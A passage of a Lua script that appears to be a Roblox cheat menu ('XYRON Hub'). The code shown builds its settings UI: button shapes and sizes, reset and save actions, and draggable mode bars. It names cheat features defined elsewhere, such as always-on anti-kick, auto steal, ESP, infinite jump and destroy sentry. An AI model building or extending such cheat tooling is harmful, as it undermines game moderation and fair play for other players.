local function snapHoldersLock(gui)
if not gui then return end
for _, holder in ipairs(gui:GetChildren()) do
if holder:IsA("Frame") or holder:IsA("TextButton") then
local key = holder.Name
if key and (key:sub(1,2) == "A_" or key:sub(1,2) == "M_") then
St._btnPos[key] = {
holder.Position.X.Scale, holder.Position.X.Offset,
holder.Position.Y.Scale, holder.Position.Y.Offset,
holder.Size.X.Offset, holder.Size.Y.Offset,
}
end
end
end
end
snapHoldersLock(PlayerGui:FindFirstChild("XYRONHubActionButtons"))
snapHoldersLock(PlayerGui:FindFirstChild("XYRONHubModeBar"))
	end)
	pcall(saveCfg)
end, 3, "guiLock")
-- Anti Kick luôn ON — chỉ hiện trạng thái, không OFF được
do
	local r = row(pageSet, 32, 4)
	local lbl = Instance.new("TextLabel")
	lbl.Size = UDim2.new(1, -16, 1, 0)
	lbl.Position = UDim2.new(0, 8, 0, 0)
	lbl.BackgroundTransparency = 1
	lbl.Text = "Anti Kick · ALWAYS ON"
	lbl.TextColor3 = Color3.fromRGB(219, 219, 219)
	lbl.Font = Enum.Font.GothamBold
	lbl.TextSize = 12
	lbl.TextXAlignment = Enum.TextXAlignment.Left
	lbl.Parent = r
end

section(pageSet, "* — BUTTON SHAPE", 10)
local shapeRow = row(pageSet, 38, 11)
for i, name in ipairs({ "Round", "Box", "Square" }) do
	local b = Instance.new("TextButton")
	b.Size = UDim2.new(0, 90, 0, 28)
	b.Position = UDim2.new(0, 12 + (i - 1) * 100, 0.5, -14)
	b.BackgroundColor3 = (St.btnShape == name) and C.accent or C.box
	b.Text = name
	b.TextColor3 = (St.btnShape == name) and Color3.fromRGB(23, 23, 23) or C.text
	b.TextSize = 12
	b.Font = Enum.Font.GothamBold
	b.AutoButtonColor = false
	b.Parent = shapeRow
	corner(b, name == "Round" and 14 or (name == "Box" and 6 or 2))
	local function pickShape()
St.btnShape = name
-- Áp shape ngay lên MỌI action button
pcall(function()
if actRefs then
for key, e in pairs(actRefs) do
if e and e.btn then
applyCorner(e.btn, name)
applyCornerToChildren(e.btn, name)
end
end
end
end)
if _G.XYRONUpdateMobileVisuals then pcall(_G.XYRONUpdateMobileVisuals) end
if _G.XYRONForceApplyShape then pcall(_G.XYRONForceApplyShape, name) end
for _, ch in ipairs(shapeRow:GetChildren()) do
if ch:IsA("TextButton") then
local on = ch.Text == name
ch.BackgroundColor3 = on and C.accent or C.box
ch.TextColor3 = on and Color3.fromRGB(23, 23, 23) or C.text
end
end
pcall(saveCfg)
	end
	b.MouseButton1Click:Connect(pickShape)
	b.Activated:Connect(pickShape)
	b.MouseButton1Down:Connect(pickShape)
end

section(pageSet, "* — BUTTON SIZE", 20)
function sizeRow(label, key, order)
	local r = row(pageSet, 38, order)
	local t = Instance.new("TextLabel")
	t.Size = UDim2.new(0.4, 0, 1, 0)
	t.Position = UDim2.new(0, 12, 0, 0)
	t.BackgroundTransparency = 1
	t.Text = label
	t.TextColor3 = C.text
	t.TextSize = 13
	t.Font = Enum.Font.Gotham
	t.TextXAlignment = Enum.TextXAlignment.Left
	t.Parent = r
	local val = Instance.new("TextLabel")
	val.Size = UDim2.new(0, 40, 0, 24)
	val.Position = UDim2.new(1, -120, 0.5, -12)
	val.BackgroundTransparency = 1
	val.Text = tostring(St.btnSizes[key] or 50)
	val.TextColor3 = C.text
	val.TextSize = 13
	val.Font = Enum.Font.GothamBold
	val.Parent = r
	local function mk(sign, x)
local b = Instance.new("TextButton")
b.Size = UDim2.new(0, 28, 0, 28)
b.Position = UDim2.new(1, x, 0.5, -14)
b.BackgroundColor3 = C.box
b.Text = sign
b.TextColor3 = C.text
b.TextSize = 16
b.Font = Enum.Font.GothamBold
b.AutoButtonColor = false
b.Active = true
b.ZIndex = 30
b.Parent = r
corner(b, 7)
local function fire()
local cur = tonumber(St.btnSizes[key]) or 50
cur = math.clamp(cur + (sign == "+" and 5 or -5), 20, 200)
St.btnSizes[key] = cur
val.Text = tostring(cur)
if _G.XYRONUpdateMobileVisuals then pcall(_G.XYRONUpdateMobileVisuals) end
if _G.XYRONApplyMobile then pcall(_G.XYRONApplyMobile) end
-- Speed 3Mode: rebuild để áp chiều cao mới
if key == "mode" and _G.XYRONBuildV2ModeBar then pcall(_G.XYRONBuildV2ModeBar) end
saveCfg()
end
b.MouseButton1Click:Connect(fire)
b.Activated:Connect(fire)
	end
	mk("-", -80)
	mk("+", -44)
end
sizeRow("All Scale %", "mode", 21) -- reuse mode key for display; actual all scale below
-- all scale
local scaleRow = row(pageSet, 38, 22)
local st = Instance.new("TextLabel")
st.Size = UDim2.new(0.4, 0, 1, 0)
st.Position = UDim2.new(0, 12, 0, 0)
st.BackgroundTransparency = 1
st.Text = "All Buttons Scale"
st.TextColor3 = C.text
st.TextSize = 13
st.Font = Enum.Font.Gotham
st.TextXAlignment = Enum.TextXAlignment.Left
st.Parent = scaleRow
local scaleVal = Instance.new("TextLabel")
scaleVal.Size = UDim2.new(0, 48, 0, 24)
scaleVal.Position = UDim2.new(1, -128, 0.5, -12)
scaleVal.BackgroundTransparency = 1
scaleVal.Text = tostring(math.floor(St.btnScale * 100)) .. "%"
scaleVal.TextColor3 = C.text
scaleVal.TextSize = 13
scaleVal.Font = Enum.Font.GothamBold
scaleVal.Parent = scaleRow
for _, info in ipairs({ { "-", -80 }, { "+", -44 } }) do
	local b = Instance.new("TextButton")
	b.Size = UDim2.new(0, 28, 0, 28)
	b.Position = UDim2.new(1, info[2], 0.5, -14)
	b.BackgroundColor3 = C.box
	b.Text = info[1]
	b.TextColor3 = C.text
	b.TextSize = 16
	b.Font = Enum.Font.GothamBold
	b.AutoButtonColor = false
	b.Active = true
	b.ZIndex = 30
	b.Parent = scaleRow
	corner(b, 7)
	function fire()
St.btnScale = math.clamp((tonumber(St.btnScale) or 1) + (info[1] == "+" and 0.05 or -0.05), 0.3, 2.0)
scaleVal.Text = tostring(math.floor(St.btnScale * 100)) .. "%"
if _G.XYRONUpdateMobileVisuals then pcall(_G.XYRONUpdateMobileVisuals) end
if _G.XYRONApplyMobile then pcall(_G.XYRONApplyMobile) end
-- rebuild V2 bar to pick new scale defaults
if _G.XYRONBuildV2ModeBar then pcall(_G.XYRONBuildV2ModeBar) end
saveCfg()
	end
	b.MouseButton1Click:Connect(fire)
	b.Activated:Connect(fire)
end
sizeRow("Size: Speed 3Mode", "mode", 22.5)
sizeRow("Size: Drop", "drop", 23)
sizeRow("Size: Insta", "insta", 24)
sizeRow("Size: TP", "tp", 25)
sizeRow("Size: Sentry", "sentry", 25.5)
sizeRow("Size: Auto Steal", "steal", 26)


section(pageSet, "* — MENU UI SCALE", 28)
local menuScaleRow = row(pageSet, 36, 29)
local msl = Instance.new("TextLabel")
msl.Size = UDim2.new(0.4, 0, 1, 0)
msl.Position = UDim2.new(0, 10, 0, 0)
msl.BackgroundTransparency = 1
msl.Text = "Menu Size"
msl.TextColor3 = C.text
msl.TextSize = 12
msl.Font = Enum.Font.Gotham
msl.TextXAlignment = Enum.TextXAlignment.Left
msl.Parent = menuScaleRow
local msVal = Instance.new("TextLabel")
msVal.Size = UDim2.new(0, 40, 0, 22)
msVal.Position = UDim2.new(1, -110, 0.5, -11)
msVal.BackgroundTransparency = 1
msVal.Text = tostring(math.floor((St.menuScale or 1) * 100)) .. "%"
msVal.TextColor3 = C.text
msVal.TextSize = 12
msVal.Font = Enum.Font.GothamBold
msVal.Parent = menuScaleRow
for _, info in ipairs({{"-", -72}, {"+", -40}}) do
	local b = Instance.new("TextButton")
	b.Size = UDim2.new(0, 26, 0, 26)
	b.Position = UDim2.new(1, info[2], 0.5, -13)
	b.BackgroundColor3 = C.box
	b.Text = info[1]
	b.TextColor3 = C.text
	b.TextSize = 14
	b.Font = Enum.Font.GothamBold
	b.AutoButtonColor = false
	b.Active = true
	b.ZIndex = 30
	b.Parent = menuScaleRow
	corner(b, 6)
	function fire()
St.menuScale = math.clamp((St.menuScale or 1) + (info[1] == "+" and 0.05 or -0.05), 0.7, 1.3)
msVal.Text = tostring(math.floor(St.menuScale * 100)) .. "%"
applyMenuScale()
saveCfg()
	end
	b.MouseButton1Click:Connect(fire)
	b.Activated:Connect(fire)
end

section(pageSet, "* — RESET", 30)
actionBtn(pageSet, "Reset Mobile Positions", C.accent, function()
	if _G.XYRONResetMobilePos then _G.XYRONResetMobilePos() end
	saveCfg()
end, 31)
actionBtn(pageSet, "Reset All Settings", C.danger, function()
	-- full defaults
	pcall(function() setAntiGummy(true) end)
	pcall(function() setAntiRagdoll(false) end)
	pcall(function() setAntiPaint(true) end)
	pcall(function() setAntiBoogie(true) end)
	pcall(function() setToolAim(true) end)
	pcall(function() setInfJump(true) end)
	pcall(function() setDestroySentry(false) end)
	pcall(function() setSpeedOn(true) end)
	pcall(function() setActiveMode("Normal") end)
	St.dropMode = 2
	St.instaMode = "V1"
	St.mobileBtns = true
	St.showStealBtn = true
	St.guiLock = false
	St.btnShape = "Square"
	St.btnScale = 0.75
	St.menuScale = 1
	St.btnSizes = { mode = 50, drop = 50, insta = 50, tp = 50, sentry = 50, steal = 50 }
	St._btnPos = nil
	St._modeBarPos = nil
	St._miniPos = nil
	St._mainPos = nil
	St._stealBarPos = nil
	St._tpMainPos = nil
	St.stealVer = "V1"
	St.stealRadius = 60
	St.stealPause = false
	St.stealPausePct = 75
	St.autoSteal = false
	St.modes = {
Normal = { norm = 59, steal = 30, key = Enum.KeyCode.T },
Lagger = { norm = 18, steal = 24, key = Enum.KeyCode.Q },
Custom = { norm = 33, steal = 33, key = Enum.KeyCode.C },
	}
	St.activeMode = "Normal"
	St.keys = {
Drop = Enum.KeyCode.X,
TPDown = Enum.KeyCode.F,
InstaReset = Enum.KeyCode.Z,
DestroySentry = Enum.KeyCode.H,
	}
	pcall(function() setESP(false) end)
	pcall(function() setTracer(false) end)
	pcall(function() setAntiLag(false) end)
	pcall(function() setSpamLaser(false) end)
	pcall(function() setSpamPaint(false) end)
	if type(setAutoSteal) == "function" then
pcall(function() setAutoSteal(false) end)
	end
	-- sync toggle UI
	local defs = {
antiGummy = true, antiRagdoll = false, antiPaint = true, antiBoogie = true,
toolAim = true, infJump = true, destroySentry = false, speedOn = true,
mobileBtns = true, guiLock = false,
esp = false, tracer = false, antiLag = false,
spamLaser = false, spamPaint = false,
autoSteal = false, stealPause = false, showTPPanel = true,
	}
	for k, v in pairs(defs) do
if ToggleRefs[k] and ToggleRefs[k].set then
pcall(function() ToggleRefs[k].set(v) end)
end
	end
	if _G.XYRONResetMobilePos then pcall(_G.XYRONResetMobilePos) end
	if _G.XYRONApplyMobile then pcall(_G.XYRONApplyMobile) end
	if _G.XYRONRefreshModeCards then pcall(_G.XYRONRefreshModeCards) end
	pcall(applyMenuScale)
	if _G.XYRONSyncAutoSteal then pcall(_G.XYRONSyncAutoSteal) end
	pcall(saveCfg)
	showToast("RESET ALL ✓ XYRON ON TOP")
end, 32)
actionBtn(pageSet, "Save Now", C.accent, function()
	-- snapshot vị trí menu / mini / bar trước khi ghi
	pcall(function()
if Main then
St._mainPos = {Main.Position.X.Scale, Main.Position.X.Offset, Main.Position.Y.Scale, Main.Position.Y.Offset}
end
local mini = PlayerGui:FindFirstChild("XYRONHubFullMini")
local mb = mini and mini:FindFirstChildWhichIsA("GuiObject")
if mb then
St._miniPos = {mb.Position.X.Scale, mb.Position.X.Offset, mb.Position.Y.Scale, mb.Position.Y.Offset}
end
St.menuOpen = Main and Main.Visible == true
	end)
	local ok = saveCfg()
	if ok then
showToast("SAVED ✓ XYRON ON TOP")
	else
showToast("SAVE FAIL (no writefile?)")
	end
end, 33)

----------------------------------------------------------------
-- MINI + CLOSE (no keybind)
----------------------------------------------------------------
local MiniGui = Instance.new("ScreenGui")
MiniGui.Name = "XYRONHubFullMini"
MiniGui.ResetOnSpawn = false
MiniGui.IgnoreGuiInset = true
MiniGui.DisplayOrder = 121
MiniGui.Parent = PlayerGui
-- Helper tròn khi menu ẩn (LKZ style) — kéo được, ấn mở menu
local Mini = Instance.new("TextButton")
Mini.Size = UDim2.new(0, 110, 0, 36)
Mini.Position = UDim2.new(0, 14, 0, 90)
Mini.BackgroundColor3 = Color3.fromRGB(19, 19, 19)
Mini.Text = "XYRON"
Mini.TextColor3 = C.accent
Mini.TextSize = 12
Mini.Font = Enum.Font.GothamBold
Mini.Visible = false
Mini.AutoButtonColor = false
Mini.Parent = MiniGui
corner(Mini, 8)
pcall(function() applyRyxLogoBg(Mini, 0.55) end)
local miniStroke = Instance.new("UIStroke", Mini)
miniStroke.Color = C.accent
miniStroke.Thickness = 2
miniStroke.Transparency = 0.15

do
	local dragging, dragStart, startPos, moved
	Top.InputBegan:Connect(function(input)
if St.guiLock then return end
if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
dragging = true
dragStart = input.Position
startPos = Main.Position
input.Changed:Connect(function()
if input.UserInputState == Enum.UserInputState.End then
dragging = false
St._mainPos = {Main.Position.X.Scale, Main.Position.X.Offset, Main.Position.Y.Scale, Main.Position.Y.Offset}
St.menuOpen = Main.Visible == true
pcall(saveCfg)
end
end)
end
	end)
	UIS.InputChanged:Connect(function(input)
if dragging and not St.guiLock and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
local d = input.Position - dragStart
Main.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
end
	end)
end
do
	local dragging, dragStart, startPos, moved
	-- Load vị trí nút đóng/mở đã lưu
	pcall(function()
local p = St._miniPos
if type(p) == "table" and p[1] ~= nil then
Mini.Position = UDim2.new(p[1], p[2], p[3], p[4])
end
	end)
	Mini.InputBegan:Connect(function(input)
if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
dragging = true
moved = false
dragStart = input.Position
startPos = Mini.Position
end
	end)
	UIS.InputChanged:Connect(function(input)
if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
local d = input.Position - dragStart
if math.abs(d.X) > 5 or math.abs(d.Y) > 5 then moved = true end
if moved then
Mini.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
end
end
	end)
	UIS.InputEnded:Connect(function(input)
if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then return end
if not dragging then return end
dragging = false
if moved then
St._miniPos = {Mini.Position.X.Scale, Mini.Position.X.Offset, Mini.Position.Y.Scale, Mini.Position.Y.Offset}
pcall(saveCfg)
end
	end)
	Mini.MouseButton1Click:Connect(function()
if moved then return end -- vừa kéo xong không mở menu
St.menuOpen = true
saveCfg()
if moved then return end
openMenu()
	end)
end

function openMenu()
	Main.Visible = true
	Mini.Visible = false
	St.menuOpen = true
	pcall(saveCfg)
	Main.Size = UDim2.new(0, 0, 0, MH)
	TS:Create(Main, TweenInfo.new(0.22, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
Size = UDim2.new(0, MW, 0, MH),
	}):Play()
end
function closeMenu()
	local tw = TS:Create(Main, TweenInfo.new(0.16, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
Size = UDim2.new(0, 0, 0, MH),
	})
	tw:Play()
	tw.Completed:Connect(function()
Main.Visible = false
St.menuOpen = false
pcall(function()
if Main and Main.Parent then
St._mainPos = {Main.Position.X.Scale, Main.Position.X.Offset, Main.Position.Y.Scale, Main.Position.Y.Offset}
end
end)
Mini.Visible = true
Mini.Text = "XYRON"
-- Giữ vị trí mini đã lưu; nếu chưa có thì đặt gần chỗ menu
pcall(function()
local p = St._miniPos
if type(p) == "table" and p[1] ~= nil then
Mini.Position = UDim2.new(p[1], p[2], p[3], p[4])
else
Mini.Position = UDim2.new(Main.Position.X.Scale, Main.Position.X.Offset + 8, Main.Position.Y.Scale, Main.Position.Y.Offset)
St._miniPos = {Mini.Position.X.Scale, Mini.Position.X.Offset, Mini.Position.Y.Scale, Mini.Position.Y.Offset}
end
end)
pcall(saveCfg)
	end)
end
CloseBtn.Active = true
CloseBtn.ZIndex = 50
CloseBtn.MouseButton1Click:Connect(closeMenu)
CloseBtn.Activated:Connect(closeMenu)
if Helper then
	Helper.MouseButton1Click:Connect(closeMenu)
	pcall(function() Helper.Activated:Connect(closeMenu) end)
end

----------------------------------------------------------------
-- MOBILE: 3 mode + Drop + Insta + TP
----------------------------------------------------------------
local ModeGui = Instance.new("ScreenGui")
ModeGui.Name = "XYRONHubModeBar"
ModeGui.ResetOnSpawn = false
ModeGui.IgnoreGuiInset = true
ModeGui.DisplayOrder = 2501
ModeGui.Enabled = false
ModeGui.Parent = PlayerGui

local ActGui = Instance.new("ScreenGui")
ActGui.Name = "XYRONHubActionButtons"
ActGui.ResetOnSpawn = false
ActGui.IgnoreGuiInset = true
ActGui.DisplayOrder = 2500
ActGui.Enabled = false
ActGui.Parent = PlayerGui

local modeRefs = {}
local actRefs = {}

-- Shape chỉ áp dụng cho ACTION buttons (Drop/Insta/TP/Sentry/Steal).
-- 3-mode speed (Normal/Lagger/Custom) LUÔN giữ style mặc định (Pill) như video.
function applyCorner(btn, forceShape)
	if not btn then return end
	local shape = forceShape or St.btnShape or "Square"
	-- Xoá hết UICorner cũ rồi tạo lại (tránh kẹt radius cũ)
	for _, ch in ipairs(btn:GetChildren()) do
if ch:IsA("UICorner") then pcall(function() ch:Destroy() end) end
	end
	local rad
	if shape == "Round" then
rad = UDim.new(1, 0) -- tròn
	elseif shape == "Box" then
rad = UDim.new(0, 12) -- bo vừa
	elseif shape == "Pill" then
rad = UDim.new(0, 16)
	else
rad = UDim.new(0, 2) -- Square gần vuông
	end
	local c = Instance.new("UICorner")
	c.Name = "ShapeCorner"
	c.CornerRadius = rad
	c.Parent = btn
	-- đồng bộ ảnh nền / dim
	for _, ch in ipairs(btn:GetChildren()) do
if ch:IsA("ImageLabel") or (ch:IsA("Frame") and ch.Name ~= "BtnTextOverlay") then
for _, sub in ipairs(ch:GetChildren()) do
if sub:IsA("UICorner") then pcall(function() sub:Destroy() end) end
end
local c2 = Instance.new("UICorner")
c2.Name = "ShapeCorner"
c2.CornerRadius = rad
c2.Parent = ch
end
	end
end

function applyCornerToChildren(btn, shape)
	if not btn then return end
	shape = shape or St.btnShape or "Square"
	local rad
	if shape == "Round" then rad = UDim.new(1, 0)
	elseif shape == "Box" then rad = UDim.new(0, 12)
	elseif shape == "Pill" then rad = UDim.new(0, 16)
	else rad = UDim.new(0, 2)
	end
	for _, ch in ipairs(btn:GetChildren()) do
if ch:IsA("ImageLabel") or (ch:IsA("Frame") and ch.Name ~= "BtnTextOverlay") then
for _, sub in ipairs(ch:GetChildren()) do
if sub:IsA("UICorner") then pcall(function() sub:Destroy() end) end
end
local c = Instance.new("UICorner")
c.Name = "ShapeCorner"
c.CornerRadius = rad
c.Parent = ch
end
	end
end

local MOB_BTN_IMAGE_IDS = {
	126832513729779, 81347949983999, 76940707345653, 100648743625857,
	73857705647948, 86237559415852, 81474116937197, 86668822094069,
	108384375206363, 86791880986403, 126414648469223,
}
function applyEmpireBtnBg(btn, index)
	if not btn then return end
	local old = btn:FindFirstChild("BtnBgImage")
	if old then old:Destroy() end
	local list = MOB_BTN_IMAGE_IDS
	local id = list[((tonumber(index) or 1) - 1) % #list + 1]
	if not id or id <= 0 then return end
	-- nền đậm hơn (XYRON style) nhưng chữ vẫn đọc được
	btn.BackgroundTransparency = 0.35
	btn.BackgroundColor3 = Color3.fromRGB(8, 8, 8)
	local bgImg = Instance.new("ImageLabel")
	bgImg.Name = "BtnBgImage"
	bgImg.BackgroundTransparency = 1
	bgImg.Image = "rbxassetid://" .. tostring(id)
	bgImg.ImageTransparency = 0.08 -- đậm hơn (thấp = rõ ảnh hơn)
	bgImg.ScaleType = Enum.ScaleType.Crop
	bgImg.Size = UDim2.new(1, 0, 1, 0)
	bgImg.ZIndex = (btn.ZIndex or 1)
	bgImg.Active = false
	bgImg.Selectable = false
	bgImg.Parent = btn
	-- lớp tối nhẹ để chữ trắng nổi
	local dim = Instance.new("Frame")
	dim.Name = "BtnDim"
	dim.Size = UDim2.new(1, 0, 1, 0)
	dim.BackgroundColor3 = Color3.new(0, 0, 0)
	dim.BackgroundTransparency = 0.45
	dim.BorderSizePixel = 0
	dim.ZIndex = (btn.ZIndex or 1) + 1
	dim.Active = false
	dim.Selectable = false
	dim.Parent = btn
	local rad = UDim.new(1, 0)
	if St.btnShape == "Box" then rad = UDim.new(0, 10)
	elseif St.btnShape == "Square" then rad = UDim.new(0, 4)
	end
	local c = Instance.new("UICorner")
	c.CornerRadius = rad
	c.Parent = bgImg
	local c2 = Instance.new("UICorner")
	c2.CornerRadius = rad
	c2.Parent = dim
	-- chữ trên cùng
	btn.TextTransparency = 0
	btn.TextStrokeTransparency = 0.4
	btn.TextStrokeColor3 = Color3.new(0, 0, 0)
	pcall(function() btn.ZIndex = math.max(btn.ZIndex or 1, 100) end)
	-- Empire gradient stroke on button
	local st = btn:FindFirstChildOfClass("UIStroke")
	if st and not st:FindFirstChild("EmpireOutlineGrad") then
st.Thickness = 1.6
st.Transparency = 0.1
local g = Instance.new("UIGradient")
g.Name = "EmpireOutlineGrad"
g.Color = ColorSequence.new({
ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)),
ColorSequenceKeypoint.new(0.35, Color3.fromRGB(210, 210, 210)),
ColorSequenceKeypoint.new(0.7, Color3.fromRGB(196, 196, 196)),
ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 255, 255)),
})
g.Parent = st
task.spawn(function()
local t0 = tick()
while st and st.Parent do
g.Rotation = ((tick() - t0) * 50) % 360
task.wait(0.04)
end
end)
	end
end

----------------------------------------------------------------
-- SPEED V2 MODE BAR (full GUI from XYRON Clean) — 3 mode
----------------------------------------------------------------
local v2BarButtons = {}
function _G.XYRONBuildV2ModeBar()
	pcall(function()
local old = PlayerGui:FindFirstChild("XYRONV2ModeBar")
if old then old:Destroy() end
	end)
	if not St.mobileBtns then return end
local sc = math.clamp(tonumber(St.btnScale) or 1, 0.3, 2)
	local modeBase = tonumber(St.btnSizes and St.btnSizes.mode) or 50
	-- Size: Speed 3Mode tăng CHIỀU CAO (height), width giữ vừa đủ chữ
	local V2_BTN_H = math.max(28, math.floor(modeBase * sc))
	local V2_BTN_W = math.max(72, math.floor(88 * sc)) -- rộng ổn định, không phình theo size
	local V2_CORNER = 12	local MODE_COLORS = {
Normal = {
onBg = Color3.fromRGB(212, 212, 212), onTxt = Color3.fromRGB(23, 23, 23),
offBg = Color3.fromRGB(255, 255, 255), offTxt = Color3.fromRGB(25, 25, 25),
stroke = Color3.fromRGB(236, 236, 236),
},
Lagger = {
onBg = Color3.fromRGB(212, 212, 212), onTxt = Color3.fromRGB(23, 23, 23),
offBg = Color3.fromRGB(255, 255, 255), offTxt = Color3.fromRGB(25, 25, 25),
stroke = Color3.fromRGB(236, 236, 236),
},
Custom = {
onBg = Color3.fromRGB(212, 212, 212), onTxt = Color3.fromRGB(23, 23, 23),
offBg = Color3.fromRGB(255, 255, 255), offTxt = Color3.fromRGB(25, 25, 25),
stroke = Color3.fromRGB(236, 236, 236),
},
	}
	local gui = Instance.new("ScreenGui")
	gui.Name = "XYRONV2ModeBar"
	gui.ResetOnSpawn = false
	gui.IgnoreGuiInset = true
	gui.DisplayOrder = 95
	gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
	gui.Parent = PlayerGui
	v2BarButtons = {}
	local function styleV2Btn(btn, modeName, active)
local col = MODE_COLORS[modeName] or MODE_COLORS.Normal
btn.BackgroundColor3 = active and col.onBg or col.offBg
btn.TextColor3 = active and col.onTxt or col.offTxt
local st = btn:FindFirstChildOfClass("UIStroke")
if st then
st.Color = active and col.stroke or Color3.fromRGB(211, 211, 211)
st.Transparency = active and 0.15 or 0.35
st.Thickness = active and 1.5 or 1
end
	end
	local function posFromSaved(modeName, order)
local key = "V2_" .. modeName
local t = St._btnPos and St._btnPos[key]
if type(t) == "table" and t[1] ~= nil then
return UDim2.new(t[1], t[2], t[3], t[4])
end
local gap = 10
local total = (V2_BTN_W + gap) * 3 - gap
return UDim2.new(0.5, -total / 2 + (order - 1) * (V2_BTN_W + gap), 1, -118)
	end
	local function saveV2Pos(modeName, holder)
St._btnPos = St._btnPos or {}
St._btnPos["V2_" .. modeName] = {
holder.Position.X.Scale, holder.Position.X.Offset,
holder.Position.Y.Scale, holder.Position.Y.Offset,
}
pcall(saveCfg)
	end
	local function makeV2ModeBtn(modeName, label, order)
local holder = Instance.new("Frame")
holder.Name = "V2MH_" .. modeName
holder.Size = UDim2.new(0, V2_BTN_W, 0, V2_BTN_H)
holder.Position = posFromSaved(modeName, order)
holder.BackgroundTransparency = 1
holder.BorderSizePixel = 0
holder.ZIndex = 10
holder.Active = true
holder.Parent = gui
local btn = Instance.new("TextButton")
btn.Name = "V2Bar_" .. modeName
btn.Size = UDim2.new(1, 0, 1, 0)
btn.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
btn.Text = label
btn.TextColor3 = Color3.fromRGB(25, 25, 25)
btn.Font = Enum.Font.GothamBlack
btn.TextSize = 13
btn.AutoButtonColor = false
btn.ZIndex = 12
btn.Parent = holder
Instance.new("UICorner", btn).CornerRadius = UDim.new(0, V2_CORNER)
local st = Instance.new("UIStroke", btn)
st.Thickness = 1
st.Transparency = 0.35
st.Color = Color3.fromRGB(211, 211, 211)
st.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
styleV2Btn(btn, modeName, St.activeMode == modeName)
local activeInput, pressPos, holderStart = nil, nil, nil
local moved, lastClick = false, 0
local function runClick()
local now = tick()
if now - lastClick < 0.08 then return end
lastClick = now
if type(setActiveMode) == "function" then
setActiveMode(modeName)
else
St.activeMode = modeName
end
for n, e in pairs(v2BarButtons) do
if e and e.btn then styleV2Btn(e.btn, n, n == modeName) end
end
-- sync old modeRefs if any
for n, e in pairs(modeRefs or {}) do
if e and e.style then pcall(e.style, n == modeName)
elseif e and e.btn then
e.btn.BackgroundColor3 = (n == modeName) and Color3.fromRGB(212, 212, 212) or Color3.fromRGB(255, 255, 255)
end
end
end
btn.InputBegan:Connect(function(input)
if input.UserInputType ~= Enum.UserInputType.Touch and input.UserInputType ~= Enum.UserInputType.MouseButton1 then return end
activeInput = input
pressPos = input.Position
holderStart = holder.Position
moved = false
input.Changed:Connect(function()
if input.UserInputState ~= Enum.UserInputState.End or activeInput ~= input then return end
activeInput = nil
if not moved then
runClick()
elseif not St.guiLock then
saveV2Pos(modeName, holder)
end
end)
end)
btn.Activated:Connect(function()
if moved then return end
runClick()
end)
UIS.InputChanged:Connect(function(input)
if not activeInput or not pressPos or not holderStart then return end
if activeInput.UserInputType == Enum.UserInputType.Touch then
if input ~= activeInput then return end
elseif activeInput.UserInputType == Enum.UserInputType.MouseButton1 then
if input.UserInputType ~= Enum.UserInputType.MouseMovement then return end
else return end
local dx = input.Position.X - pressPos.X
local dy = input.Position.Y - pressPos.Y
if math.abs(dx) > 4 or math.abs(dy) > 4 then moved = true end
if moved and not St.guiLock then
holder.Position = UDim2.new(holderStart.X.Scale, holderStart.X.Offset + dx, holderStart.Y.Scale, holderStart.Y.Offset + dy)
end
end)
v2BarButtons[modeName] = { holder = holder, btn = btn }
return btn
	end
	makeV2ModeBtn("Normal", "NORMAL", 1)
	makeV2ModeBtn("Lagger", "LAGGER", 2)
	makeV2ModeBtn("Custom", "CUSTOM", 3)
	_G.XYRONRefreshV2ModeBar = function()
for n, e in pairs(v2BarButtons) do
if e and e.btn then styleV2Btn(e.btn, n, St.activeMode == n) end
end
	end
end


function makeModeBtn(name, order)
	-- Size Speed 3Mode: tăng chiều cao; width ổn định
	local sc = tonumber(St.btnScale) or 1
	local modeBase = tonumber(St.btnSizes and St.btnSizes.mode) or 50
	local V2_CORNER = 12
	local h = math.max(28, math.floor(modeBase * sc))
	local w = math.max(72, math.floor(88 * sc))
	local holder = Instance.new("Frame")
	holder.Name = "M_" .. name
	holder.Size = UDim2.new(0, w, 0, h)
	local gap = 10
	local total = (w + gap) * 3 - gap
	holder.Position = UDim2.new(0.5, -total / 2 + (order - 1) * (w + gap), 1, -118)
	holder.BackgroundTransparency = 1
	holder.BorderSizePixel = 0
	holder.ZIndex = 10
	holder.Active = true
	holder.Parent = ModeGui
	-- restore saved pos
	pcall(function()
local p = St._btnPos and St._btnPos["M_" .. name]
if type(p) == "table" and p[1] ~= nil then
holder.Position = UDim2.new(p[1], p[2], p[3], p[4])
end
	end)
	local btn = Instance.new("TextButton")
	btn.Name = "ModeBtn"
	btn.Size = UDim2.new(1, 0, 1, 0)
	btn.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	btn.Text = name:upper()
	if name == "Normal" then btn.Text = "NORMAL" end
	btn.TextColor3 = Color3.fromRGB(25, 25, 25)
	btn.Font = Enum.Font.GothamBlack
	btn.TextSize = math.clamp(math.floor(h * 0.36), 11, 14)
	btn.AutoButtonColor = false
	btn.ZIndex = 12
	btn.Active = true
	btn.Parent = holder
	local corner = Instance.new("UICorner", btn)
	corner.CornerRadius = UDim.new(0, V2_CORNER)
	local st = Instance.new("UIStroke", btn)
	st.Thickness = 1
	st.Transparency = 0.35
	st.Color = Color3.fromRGB(211, 211, 211)
	st.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	local function styleMode(on)
if on then
btn.BackgroundColor3 = Color3.fromRGB(212, 212, 212)
btn.TextColor3 = Color3.fromRGB(23, 23, 23)
st.Color = Color3.fromRGB(236, 236, 236)
st.Transparency = 0.1
else
btn.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
